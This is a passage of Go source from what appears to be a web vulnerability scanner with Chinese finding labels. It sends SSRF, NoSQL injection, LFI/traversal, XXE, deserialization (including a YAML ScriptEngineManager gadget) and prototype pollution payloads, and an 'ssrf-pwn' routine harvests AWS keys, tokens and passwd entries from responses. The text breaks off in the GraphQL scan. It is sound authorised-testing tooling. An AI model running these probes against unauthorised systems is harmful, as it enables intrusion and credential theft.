package main

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"regexp"
	"sort"
	"strings"
	"sync"
	"time"
)

// --- SSRF -------------------------------------------------------------------

func ssrfScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "url")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("ssrf", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""
	res["confirmed"] = false
	res["oob_tested"] = false

	payloads := append([]string{}, ssrfURLs...)
	payloads = append(payloads, seedRaws("ssrf", "", "urls")...)
	payloads = dedupeStrings(payloads)
	if len(payloads) > 60 {
		payloads = payloads[:60]
	}
	// Evidence-based disclosure detection.
	for _, payload := range payloads {
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			continue
		}
		cleaned := strings.ReplaceAll(r.Text, payload, "")
		cleanedBase := strings.ReplaceAll(base.Text, "1", "")
		if pat, ok := matchList(ssrfEvidencePatterns, cleaned); ok {
			if _, baseOK := matchList(ssrfEvidencePatterns, cleanedBase); baseOK {
				continue
			}
			res["vulnerable"] = true
			res["type"] = "disclosure"
			res["payload"] = payload
			res["confirmed"] = true
			addFinding(res, findingSpec{
				Type: "ssrf", Severity: "high", Title: "SSRF（回显/文件读取）",
				URL: rawURL, Param: param, Payload: payload,
				Evidence:        fmt.Sprintf("响应命中证据 %s: %s", pat, respPreview(r, 120)),
				ConfidenceScore: 0.88,
			})
			break
		}
	}
	// Internal reachability by response difference.
	if v, _ := res["vulnerable"].(bool); !v {
		probes := ssrfInternalProbes
		if len(probes) > 8 {
			probes = probes[:8]
		}
		for _, payload := range probes {
			r := sendProbe(ctx, s, rawURL, param, payload, post, data)
			if !respOK(r) {
				continue
			}
			if similarResponse(base, r) {
				continue
			}
			lenDelta := absInt(len(r.Body) - len(base.Body))
			if r.Status != base.Status && (r.Status == 200 || r.Status == 301 || r.Status == 302 || r.Status == 401 || r.Status == 403) {
				res["vulnerable"] = true
				res["type"] = "internal_reachable"
				res["payload"] = payload
				addFinding(res, findingSpec{
					Type: "ssrf_internal", Severity: "medium", Title: "SSRF（内网可达）",
					URL: rawURL, Param: param, Payload: payload,
					Evidence:        fmt.Sprintf("状态码/响应差异: %d->%d len_delta=%d", base.Status, r.Status, lenDelta),
					ConfidenceScore: 0.45,
				})
				break
			}
			if lenDelta > 80 && r.Status == 200 {
				res["vulnerable"] = true
				res["type"] = "internal_reachable"
				res["payload"] = payload
				addFinding(res, findingSpec{
					Type: "ssrf_internal", Severity: "medium", Title: "SSRF（内网可达）",
					URL: rawURL, Param: param, Payload: payload,
					Evidence:        fmt.Sprintf("响应长度差异 %d 字节", lenDelta),
					ConfidenceScore: 0.4,
				})
				break
			}
		}
	}
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func ssrfScanRun(ctx context.Context, args callArgs) (any, error) { return ssrfScan(ctx, args) }

type ssrfReadHit struct {
	Payload  string `json:"payload"`
	Evidence string `json:"evidence"`
	Size     int    `json:"size"`
	Type     string `json:"type"`
}

func ssrfPwnScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "url")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("ssrf-pwn", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""
	res["reads"] = []ssrfReadHit{}
	res["credentials_found"] = []string{}
	baseBody := base.Text

	payloads := append([]string{}, ssrfURLs...)
	payloads = append(payloads, seedRaws("ssrf", "", "urls")...)
	payloads = dedupeStrings(payloads)
	if len(payloads) > 70 {
		payloads = payloads[:70]
	}
	credPatterns := []*regexp.Regexp{
		regexp.MustCompile(`AKIA[0-9A-Z]{16}`),
		regexp.MustCompile(`(?i)aws_secret_access_key\s*[=:]\s*["']?([A-Za-z0-9/+=]{20,})`),
		regexp.MustCompile(`(?i)"SecretAccessKey"\s*:\s*"([^"]+)"`),
		regexp.MustCompile(`(?i)"Token"\s*:\s*"([^"]{20,})"`),
		regexp.MustCompile(`(?m)^([a-zA-Z0-9_-]+):([^:]+:\d+:\d+:[^:]*:[^:]*:[^:]+)$`),
	}
	creds := map[string]bool{}
	reads := []ssrfReadHit{}
	for _, payload := range payloads {
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			continue
		}
		cleaned := strings.ReplaceAll(r.Text, payload, "")
		pat, ok := matchList(ssrfEvidencePatterns, cleaned)
		if !ok {
			for _, cr := range credPatterns {
				if cr.MatchString(cleaned) && !cr.MatchString(baseBody) {
					ok = true
					pat = cr.String()
					break
				}
			}
		}
		if !ok {
			continue
		}
		if _, baseOK := matchList(ssrfEvidencePatterns, baseBody); baseOK && strings.Contains(baseBody, pat) {
			continue
		}
		hit := ssrfReadHit{Payload: payload, Evidence: sanitizePreview(cleaned, 200), Size: len(cleaned), Type: "disclosure"}
		reads = append(reads, hit)
		for _, cr := range credPatterns {
			for _, m := range cr.FindAllString(cleaned, 5) {
				if !strings.Contains(baseBody, m) && len(m) < 300 {
					creds[m] = true
				}
			}
		}
		addFinding(res, findingSpec{
			Type: "ssrf_pwn", Severity: "high", Title: "SSRF 敏感数据读取: " + payload,
			URL: rawURL, Param: param, Payload: payload,
			Evidence:        "命中 " + pat + ": " + sanitizePreview(cleaned, 140),
			ConfidenceScore: 0.88,
		})
		if len(reads) >= 8 {
			break
		}
	}
	res["reads"] = reads
	res["credentials_found"] = mapKeys(creds)
	res["count"] = len(reads)
	if len(reads) == 0 {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func ssrfPwnRun(ctx context.Context, args callArgs) (any, error) { return ssrfPwnScan(ctx, args) }

func ssrfLateralScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "url")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("ssrf-lateral", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["targets"] = []map[string]any{}
	fingerprints := []string{
		"redis_version", "+PONG", "SSH-2.0", "220 ", "MySQL", "mariadb", "mongodb",
		"elasticsearch", "cluster_name", "HTTP/1.", "Server: nginx", "Docker", "801", "HTTP/1.1 200",
	}
	for _, payload := range ssrfInternalProbes {
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			continue
		}
		cleaned := strings.ReplaceAll(r.Text, payload, "")
		fp, hasFP := strContainsAnyFold(cleaned, fingerprints)
		statusDiff := r.Status != base.Status
		lenDelta := absInt(len(r.Body) - len(base.Body))
		similar := similarResponse(base, r)
		if hasFP || statusDiff || (!similar && lenDelta > 80) {
			ev := ""
			if hasFP {
				ev = "内部服务指纹: " + fp
			} else if statusDiff {
				ev = fmt.Sprintf("状态码 %d -> %d", base.Status, r.Status)
			} else {
				ev = fmt.Sprintf("响应长度差异 %d", lenDelta)
			}
			t := map[string]any{
				"payload": payload, "status": r.Status, "length_delta": lenDelta, "evidence": ev,
			}
			list, _ := res["targets"].([]map[string]any)
			res["targets"] = append(list, t)
			addFinding(res, findingSpec{
				Type: "ssrf_lateral", Severity: "medium", Title: "SSRF 横向探测命中 " + payload,
				URL: rawURL, Param: param, Payload: payload, Evidence: ev,
				ConfidenceScore: 0.5,
			})
		}
	}
	return finishResult(res), nil
}

func ssrfLateralRun(ctx context.Context, args callArgs) (any, error) {
	return ssrfLateralScan(ctx, args)
}

// --- NoSQL injection --------------------------------------------------------

func nosqliScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "id")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("nosqli", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""

	errorPayloads := append([]string{}, nosqliErrorPayloads...)
	errorPayloads = append(errorPayloads, seedRaws("nosqli", "", "json", "boolean")...)
	errorPayloads = dedupeStrings(errorPayloads)
	if len(errorPayloads) > 40 {
		errorPayloads = errorPayloads[:40]
	}
	for _, payload := range errorPayloads {
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			continue
		}
		if pat, ok := matchList(nosqliErrorPatterns, r.Text); ok && !strings.Contains(base.Text, pat) {
			res["vulnerable"] = true
			res["type"] = "error"
			res["payload"] = payload
			addFinding(res, findingSpec{
				Type: "nosqli", Severity: "high", Title: "NoSQL 注入（报错型）",
				URL: rawURL, Param: param, Payload: payload,
				Evidence:        "命中 NoSQL 错误特征: " + pat,
				ConfidenceScore: 0.85,
			})
			break
		}
	}

	// Boolean-based via comparison pairs.
	if v, _ := res["vulnerable"].(bool); !v {
		for i := 0; i < len(nosqliBoolTruePayloads) && i < len(nosqliBoolFalsePayloads); i++ {
			tp, fp := nosqliBoolTruePayloads[i], nosqliBoolFalsePayloads[i]
			rt := sendProbe(ctx, s, rawURL, param, tp, post, data)
			rf := sendProbe(ctx, s, rawURL, param, fp, post, data)
			if ok, ev := boolPairScore(base, rt, rf); ok {
				res["vulnerable"] = true
				res["type"] = "boolean"
				res["payload"] = tp
				addFinding(res, findingSpec{
					Type: "nosqli_boolean", Severity: "high", Title: "NoSQL 注入（布尔盲注）",
					URL: rawURL, Param: param, Payload: tp, Evidence: ev,
					ConfidenceScore: 0.7,
				})
				break
			}
		}
	}

	// JSON body operator injection.
	if v, _ := res["vulnerable"].(bool); !v {
		trueBody := map[string]any{param: map[string]any{"$ne": ""}}
		falseBody := map[string]any{param: map[string]any{"$ne": "aimy_missing_" + randomID(6)}}
		baseBody := map[string]any{param: "1"}
		rb := sendJSONProbe(ctx, s, rawURL, baseBody)
		rt := sendJSONProbe(ctx, s, rawURL, trueBody)
		rf := sendJSONProbe(ctx, s, rawURL, falseBody)
		if respOK(rt) && respOK(rf) && respOK(rb) {
			if ok, ev := boolPairScore(rb, rt, rf); ok {
				res["vulnerable"] = true
				res["type"] = "json"
				res["payload"] = `{"` + param + `": {"$ne": ""}}`
				addFinding(res, findingSpec{
					Type: "nosqli_json", Severity: "high", Title: "NoSQL 注入（JSON 操作符）",
					URL: rawURL, Param: param, Payload: `{"` + param + `": {"$ne": ""}}`,
					Evidence: ev, ConfidenceScore: 0.68,
				})
			}
		}
	}

	// Query/form bracket operator injection.
	if v, _ := res["vulnerable"].(bool); !v {
		rt := sendProbe(ctx, s, rawURL, param+"[$ne]", "1", post, data)
		rf := sendProbe(ctx, s, rawURL, param+"[$ne]", "aimy_missing", post, data)
		if ok, ev := boolPairScore(base, rt, rf); ok {
			res["vulnerable"] = true
			res["type"] = "operator"
			res["payload"] = param + "[$ne]=1"
			addFinding(res, findingSpec{
				Type: "nosqli_operator", Severity: "high", Title: "NoSQL 注入（操作符）",
				URL: rawURL, Param: param, Payload: param + "[$ne]=1",
				Evidence: ev, ConfidenceScore: 0.65,
			})
		}
	}

	// Time-based.
	if v, _ := res["vulnerable"].(bool); !v {
		baseDur := durationOf(base)
		for _, payload := range nosqliTimePayloads {
			r := sendProbe(ctx, s, rawURL, param, payload, post, data)
			if !respOK(r) {
				continue
			}
			elapsed := durationOf(r)
			if elapsed >= baseDur+1600*time.Millisecond && elapsed >= 1800*time.Millisecond {
				res["vulnerable"] = true
				res["type"] = "time"
				res["payload"] = payload
				addFinding(res, findingSpec{
					Type: "nosqli_time", Severity: "high", Title: "NoSQL 注入（时间盲注）",
					URL: rawURL, Param: param, Payload: payload,
					Evidence:        fmt.Sprintf("延迟 %.2fs（基线 %.2fs）", elapsed.Seconds(), baseDur.Seconds()),
					ConfidenceScore: 0.72,
				})
				break
			}
		}
	}
	if v, _ := res["vulnerable"].(bool); v {
		res["confirmed"] = true
	} else {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func nosqliScanRun(ctx context.Context, args callArgs) (any, error) { return nosqliScan(ctx, args) }

// --- LFI --------------------------------------------------------------------

var reBase64Blob = regexp.MustCompile(`[A-Za-z0-9+/]{24,}={0,2}`)

func base64Disclosure(body string) (string, bool) {
	matches := reBase64Blob.FindAllString(body, 20)
	for _, m := range matches {
		for _, enc := range []*base64.Encoding{base64.StdEncoding, base64.RawStdEncoding, base64.URLEncoding} {
			dec, err := enc.DecodeString(strings.TrimRight(m, "="))
			if err != nil || len(dec) < 12 {
				continue
			}
			s := string(dec)
			if strings.Contains(s, "root:") || strings.Contains(s, "<?php") ||
				strings.Contains(s, "[extensions]") || strings.Contains(s, "[fonts]") ||
				strings.Contains(s, "DB_PASSWORD") || strings.Contains(s, "LFI_TEST") {
				return sanitizePreview(s, 160), true
			}
		}
	}
	return "", false
}

func lfiScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := args.str("param", "file")
	post := args.boolv("post")
	data := postDataMap(args)
	base := baselineResp(ctx, s, rawURL, param, post, data)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("lfi", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""
	res["rce_available"] = false

	var payloads []string
	payloads = append(payloads, lfiTraversalPayloads...)
	payloads = append(payloads, seedRaws("lfi", "", "traversal")...)
	payloads = append(payloads, lfiEncodingPayloads...)
	payloads = append(payloads, seedRaws("lfi", "", "encoded")...)
	payloads = append(payloads, lfiPHPWrappers...)
	payloads = append(payloads, seedRaws("lfi", "", "php_wrappers")...)
	payloads = append(payloads, lfiPharPayloads...)
	for _, lp := range lfiLogPoisonPaths {
		payloads = append(payloads, "../../../../.."+lp, "..%2f..%2f..%2f..%2f..%2f"+strings.TrimLeft(lp, "/"))
	}
	for _, fp := range lfiProcFDPaths[:10] {
		payloads = append(payloads, "../../../../.."+fp)
	}
	payloads = dedupeStrings(payloads)
	if len(payloads) > 75 {
		payloads = payloads[:75]
	}
	patterns := cachedCompiled("lfi_evidence", func() []namedRegex { return compiledNamed(lfiEvidencePatterns) })

	var mu sync.Mutex
	stop := false
	forEachConcurrent(payloads, 6, func(payload string) {
		mu.Lock()
		if stop {
			mu.Unlock()
			return
		}
		mu.Unlock()
		r := sendProbe(ctx, s, rawURL, param, payload, post, data)
		if !respOK(r) {
			return
		}
		cleaned := strings.ReplaceAll(r.Text, payload, "")
		label, ok := matchNamed(patterns, cleaned)
		evidence := ""
		ftype := "path_traversal"
		if ok {
			evidence = fmt.Sprintf("命中特征 %s (%s)", label, respPreview(r, 100))
		} else if dec, b64ok := base64Disclosure(cleaned); b64ok {
			ok = true
			ftype = "base64_disclosure"
			evidence = "Base64 解码后命中: " + dec
		}
		if !ok {
			return
		}
		if _, baseOK := matchNamed(patterns, base.Text); baseOK && strings.Contains(base.Text, label) && ftype != "base64_disclosure" {
			return
		}
		mu.Lock()
		defer mu.Unlock()
		if stop {
			return
		}
		stop = true
		res["vulnerable"] = true
		res["type"] = ftype
		res["payload"] = payload
		if strings.Contains(evidence, "uid=") || strings.Contains(evidence, "gid=") || strings.Contains(payload, "expect://") {
			res["rce_available"] = true
		}
		addFinding(res, findingSpec{
			Type: ftype, Severity: "high", Title: "本地文件包含 / 路径穿越",
			URL: rawURL, Param: param, Payload: payload, Evidence: evidence,
			ConfidenceScore: 0.86,
			Details:         map[string]any{"evidence_label": label},
		})
	})
	res["count"] = len(res["findings"].([]map[string]any))
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func lfiScanRun(ctx context.Context, args callArgs) (any, error) { return lfiScan(ctx, args) }

// --- XXE --------------------------------------------------------------------

func xxeScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := strings.TrimSpace(args.str("param", ""))
	res := newResult("xxe", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""

	xmlBase := `<?xml version="1.0"?><root><test>1</test></root>`
	base := s.request(ctx, rawURL, reqOpts{Method: "POST", RawBody: []byte(xmlBase), Headers: map[string]string{"Content-Type": "application/xml"}})
	if !respOK(base) {
		return nil, codedError{msg: "目标不可达", code: "command_failed"}
	}
	patterns := cachedCompiled("xxe_evidence", func() []namedRegex { return compiledNamed(namedPatternsFromStrings(xxeEvidencePatterns)) })
	_, baseHit := matchNamed(patterns, base.Text)

	for _, payload := range xxePayloads {
		// Primary: raw XML body.
		r := s.request(ctx, rawURL, reqOpts{Method: "POST", RawBody: []byte(payload), Headers: map[string]string{"Content-Type": "application/xml"}})
		checkedExternal := false
		if respOK(r) {
			cleaned := strings.ReplaceAll(r.Text, payload, "")
			if label, ok := matchNamed(patterns, cleaned); ok && !baseHit {
				res["vulnerable"] = true
				res["type"] = "xxe"
				res["payload"] = payload
				addFinding(res, findingSpec{
					Type: "xxe", Severity: "high", Title: "XXE 外部实体注入",
					URL: rawURL, Payload: payload,
					Evidence:        "响应命中 XXE 特征 " + label + ": " + respPreview(r, 100),
					ConfidenceScore: 0.88,
				})
				break
			}
			if base.Status < 500 && r.Status == 500 && strings.Contains(strings.ToLower(r.Text), "entity") {
				res["vulnerable"] = true
				res["type"] = "xxe_error"
				res["payload"] = payload
				addFinding(res, findingSpec{
					Type: "xxe", Severity: "medium", Title: "XXE 候选（实体解析报错）",
					URL: rawURL, Payload: payload,
					Evidence: "响应 500 并出现 entity 相关错误", ConfidenceScore: 0.5,
				})
				break
			}
		}
		// Secondary: form parameter injection when param given.
		if param != "" && !checkedExternal {
			pr := sendProbe(ctx, s, rawURL, param, payload, true, nil)
			if respOK(pr) {
				cleaned := strings.ReplaceAll(pr.Text, payload, "")
				if label, ok := matchNamed(patterns, cleaned); ok && !baseHit {
					res["vulnerable"] = true
					res["type"] = "xxe"
					res["payload"] = payload
					addFinding(res, findingSpec{
						Type: "xxe", Severity: "high", Title: "XXE 外部实体注入（表单参数）",
						URL: rawURL, Param: param, Payload: payload,
						Evidence: "响应命中 XXE 特征 " + label, ConfidenceScore: 0.82,
					})
					break
				}
			}
		}
	}
	if v, _ := res["vulnerable"].(bool); v {
		res["confirmed"] = true
	} else {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func namedPatternsFromStrings(list []string) []namedPattern {
	out := make([]namedPattern, 0, len(list))
	for _, p := range list {
		out = append(out, namedPattern{Re: p, Name: p})
	}
	return out
}

func xxeScanRun(ctx context.Context, args callArgs) (any, error) { return xxeScan(ctx, args) }

// --- insecure deserialization ----------------------------------------------

func javaSerializedPayload() []byte {
	raw := []byte{
		0xac, 0xed, 0x00, 0x05, 0x73, 0x72, 0x00, 0x11, 0x6a, 0x61, 0x76, 0x61,
		0x2e, 0x6c, 0x61, 0x6e, 0x67, 0x2e, 0x49, 0x6e, 0x74, 0x65, 0x67, 0x65,
		0x72, 0x12, 0xe2, 0xa0, 0xa4, 0xf7, 0x81, 0x87, 0x38, 0x02, 0x00, 0x01,
		0x49, 0x00, 0x05, 0x76, 0x61, 0x6c, 0x75, 0x65, 0x78, 0x70, 0x00, 0x00,
		0x00, 0x01,
	}
	return raw
}

func deserScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := strings.TrimSpace(args.str("param", ""))
	base := s.get(ctx, rawURL, nil)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("deser", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	res["payload"] = ""
	res["attempts"] = []map[string]any{}

	errors := cachedCompiled("deser_errors", func() []namedRegex {
		return compiledNamed(namedPatternsFromStrings(deserErrorPatterns))
	})
	_, baseHit := matchNamed(errors, base.Text)
	checkResp := func(r *httpResult, vector, payload string) bool {
		if !respOK(r) {
			return false
		}
		cleaned := strings.ReplaceAll(r.Text, payload, "")
		if label, ok := matchNamed(errors, cleaned); ok && !baseHit {
			res["vulnerable"] = true
			res["type"] = vector
			res["payload"] = payload
			addFinding(res, findingSpec{
				Type: "deserialization", Severity: "high", Title: "不安全反序列化（" + vector + "）",
				URL: rawURL, Param: param, Payload: payload,
				Evidence:        "响应命中反序列化错误特征: " + label,
				ConfidenceScore: 0.8,
			})
			return true
		}
		if base.Status < 500 && r.Status == 500 {
			res["vulnerable"] = true
			res["type"] = vector
			res["payload"] = payload
			addFinding(res, findingSpec{
				Type: "deserialization", Severity: "medium", Title: "不安全反序列化候选（" + vector + "）",
				URL: rawURL, Param: param, Payload: payload,
				Evidence: "畸形载荷触发 HTTP 500", ConfidenceScore: 0.45,
			})
			return true
		}
		return false
	}
	postRaw := func(body string, ctype string) *httpResult {
		return s.request(ctx, rawURL, reqOpts{Method: "POST", RawBody: []byte(body), Headers: map[string]string{"Content-Type": ctype}})
	}

	// 1. PHP serialized payloads.
	for _, payload := range []string{`O:8:"stdClass":0:{}`, `O:7:"stdClass":0:{}`, `a:1:{i:0;s:4:"test";}`, `O:4:"Test":1:{s:1:"x";s:1:"y";}`} {
		if checkResp(postRaw(payload, "application/x-www-form-urlencoded"), "php_post", payload) {
			break
		}
		if param != "" {
			if checkResp(postRaw(param+"="+payload, "application/x-www-form-urlencoded"), "php_form", payload) {
				break
			}
			r := s.request(ctx, rawURL, reqOpts{Method: http.MethodGet, Headers: map[string]string{"Cookie": param + "=" + payload}})
			if checkResp(r, "php_cookie", payload) {
				break
			}
		}
	}
	// 2. Java serialized stream.
	if v, _ := res["vulnerable"].(bool); !v {
		javaB64 := base64.StdEncoding.EncodeToString(javaSerializedPayload())
		if checkResp(postRaw(javaB64, "application/x-java-serialized-object"), "java_post_b64", javaB64) {
			// done
		} else if checkResp(postRaw(string(javaSerializedPayload()), "application/octet-stream"), "java_post_raw", "aced0005") {
			// done
		}
	}
	// 3. YAML payload.
	if v, _ := res["vulnerable"].(bool); !v {
		yamlPayload := "!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL [\"http://127.0.0.1/\"]]]]"
		checkResp(postRaw(yamlPayload, "application/yaml"), "yaml_post", yamlPayload)
	}
	// 4. JSON type confusion payloads.
	if v, _ := res["vulnerable"].(bool); !v {
		jsonPayload := `{"@type":"java.lang.AutoCloseable","x":"y"}`
		checkResp(postRaw(jsonPayload, "application/json"), "json_post", jsonPayload)
	}
	res["tested"] = len(res["findings"].([]map[string]any))
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

func deserScanRun(ctx context.Context, args callArgs) (any, error) { return deserScan(ctx, args) }

// --- prototype pollution ----------------------------------------------------

func protoPollutionRun(ctx context.Context, args callArgs) (any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	param := strings.TrimSpace(args.str("param", ""))
	base := s.get(ctx, rawURL, nil)
	if err := requireReachable(base); err != nil {
		return nil, err
	}
	res := newResult("proto-pollution", rawURL)
	res["url"] = rawURL
	res["parameter"] = param
	res["type"] = ""
	marker := "PP_" + randomID(10)
	payloadsGet := []string{
		fmt.Sprintf("__proto__[%s]=true", marker),
		fmt.Sprintf("__proto__.%s=true", marker),
		fmt.Sprintf("constructor[prototype][%s]=true", marker),
		fmt.Sprintf("constructor.prototype.%s=true", marker),
	}
	if param != "" {
		for _, payload := range payloadsGet {
			r := sendProbe(ctx, s, rawURL, param, payload, false, nil)
			if respOK(r) && strings.Contains(r.Text, marker) && !strings.Contains(base.Text, marker) {
				res["vulnerable"] = true
				res["type"] = "get"
				addFinding(res, findingSpec{
					Type: "proto_pollution", Severity: "medium", Title: "原型链污染（GET 参数）",
					URL: rawURL, Param: param, Payload: payload,
					Evidence: "响应回显注入标记 " + marker, ConfidenceScore: 0.65,
				})
				break
			}
		}
		if v, _ := res["vulnerable"].(bool); !v {
			for _, payload := range payloadsGet[:2] {
				r := sendProbe(ctx, s, rawURL, param, payload, true, nil)
				if respOK(r) && strings.Contains(r.Text, marker) && !strings.Contains(base.Text, marker) && r.Status < 500 {
					res["vulnerable"] = true
					res["type"] = "post"
					addFinding(res, findingSpec{
						Type: "proto_pollution", Severity: "medium", Title: "原型链污染（POST 参数）",
						URL: rawURL, Param: param, Payload: payload,
						Evidence: "响应回显注入标记 " + marker, ConfidenceScore: 0.65,
					})
					break
				}
			}
		}
	}
	if v, _ := res["vulnerable"].(bool); !v {
		bodies := []struct {
			Type string
			Body map[string]any
		}{
			{"json", map[string]any{"__proto__": map[string]any{marker: "true"}}},
			{"json", map[string]any{"constructor": map[string]any{"prototype": map[string]any{marker: "true"}}}},
			{"deep_merge", map[string]any{"a": map[string]any{"__proto__": map[string]any{marker: "true"}}}},
			{"deep_merge", map[string]any{"a": map[string]any{"b": map[string]any{"__proto__": map[string]any{marker: "true"}}}}},
		}
		for _, b := range bodies {
			r := sendJSONProbe(ctx, s, rawURL, b.Body)
			if !respOK(r) || r.Status >= 500 {
				continue
			}
			low := strings.ToLower(r.Text)
			hasErr := strings.Contains(low, "error") || strings.Contains(low, "exception") || strings.Contains(low, "invalid")
			if strings.Contains(r.Text, marker) || (!hasErr && (r.Status == 200 || r.Status == 201 || r.Status == 204)) {
				res["vulnerable"] = true
				res["type"] = b.Type
				payloadJSON, _ := json.Marshal(b.Body)
				addFinding(res, findingSpec{
					Type: "proto_pollution", Severity: "medium", Title: "原型链污染（JSON " + b.Type + "）",
					URL: rawURL, Payload: string(payloadJSON),
					Evidence:        fmt.Sprintf("JSON 载荷被接受 HTTP %d", r.Status),
					ConfidenceScore: 0.45,
				})
				break
			}
		}
	}
	if v, _ := res["vulnerable"].(bool); !v {
		res["confidence"] = "low"
		res["confidence_score"] = 0.0
	}
	return finishResult(res), nil
}

// --- GraphQL ----------------------------------------------------------------

type graphqlSchemaInfo struct {
	Endpoint      string
	Types         int
	Mutations     []string
	Queries       []string
	Introspection bool
}

func hasGraphQLSchema(body string) (types, mutations, queries int, ok bool) {
	var doc struct {
		Data struct {
			Schema struct {
				QueryType *struct {
					Name string `json:"name"`
				} `json:"queryType"`
				MutationType *struct {
					Name string `json:"name"`
				} `json:"mutationType"`
				Types []struct {
					Name   string `json:"name"`
					Kind   string `json:"kind"`
					Fields []struct {
						Name string `json:"name"`
					} `json:"fields"`
				} `json:"types"`
			} `json:"__schema"`
		} `json:"data"`
	}
	if json.Unmarshal([]byte(body), &doc) != nil {
		return 0, 0, 0, false
	}
	schema := doc.Data.Schema
	if len(schema.Types) == 0 {
		return 0, 0, 0, false
	}
	typeMap := map[string][]string{}
	for _, t := range schema.Types {
		var names []string
		for _, f := range t.Fields {
			names = append(names, f.Name)
		}
		typeMap[t.Name] = names
	}
	if schema.QueryType != nil {
		queries = len(typeMap[schema.QueryType.Name])
	}
	if schema.MutationType != nil {
		mutations = len(typeMap[schema.MutationType.Name])
	}
	return len(schema.Types), mutations, queries, len(schema.Types) > 5
}

var graphqlMutationLabels = map[string]string{
	"login": "登录", "createUser": "创建用户", "register": "注册", "deleteUser": "删除用户",
	"updateRole": "修改角色", "createPost": "创建内容",
}

func graphqlEndpointList(rawURL string) []string {
	base := strings.TrimRight(rawURL, "/")
	low := strings.ToLower(base)
	out := []string{}
	if strings.Contains(low, "/graphql") || strings.Contains(low, "/graphiql") ||
		strings.Contains(low, "/query") {
		out = append(out, base)
	} else {
		out = append(out, base+"/graphql")
	}
	for _, p := range graphqlPaths {
		u := base + p
		if !containsString(out, u) && !strings.HasSuffix(low, p) {
			out = append(out, u)
		}
	}
	return out
}

func probeGraphQLSchema(ctx context.Context, s *httpSession, endpoints []string) graphqlSchemaInfo {
	info := graphqlSchemaInfo{}
	var body map[string]any
	if !jsonUnmarshalString(graphqlIntrospection, &body) {
		return info
	}
	for _, ep := range endpoints {
		r := s.postJSON(ctx, ep, body, nil)
		if !respOK(r) || r.Status != 200 {
			continue
		}
		types, muts, queries, ok := hasGraphQLSchema(r.Text)
		if ok || types > 0 {
			info.Endpoint = ep
			info.Types = types
			info.Mutations = make([]string, muts)
			info.Queries = make([]string, queries)
			info.Introspection = ok
			return info
		}
	}
	return info
}

func graphqlScan(ctx context.Context, args callArgs) (map[string]any, error) {
	rawURL, err := requiredURL(args)
	if err != nil {
		return nil, err
	}
	s, err := openSession(args)
	if err != nil {
		return nil, err
	}
	res := newResult("graphql", rawURL)
	res["url"] = rawURL
	res["endpoints"] = []string{}
	res["introspection"] = false
	res["types_found"] = 0
	endpoints := graphqlEndpointList(rawURL)
	var body map[string]any
	_ = jsonUnmarshalString(graphqlIntrospection, &body)
	for _, ep := range endpoints {
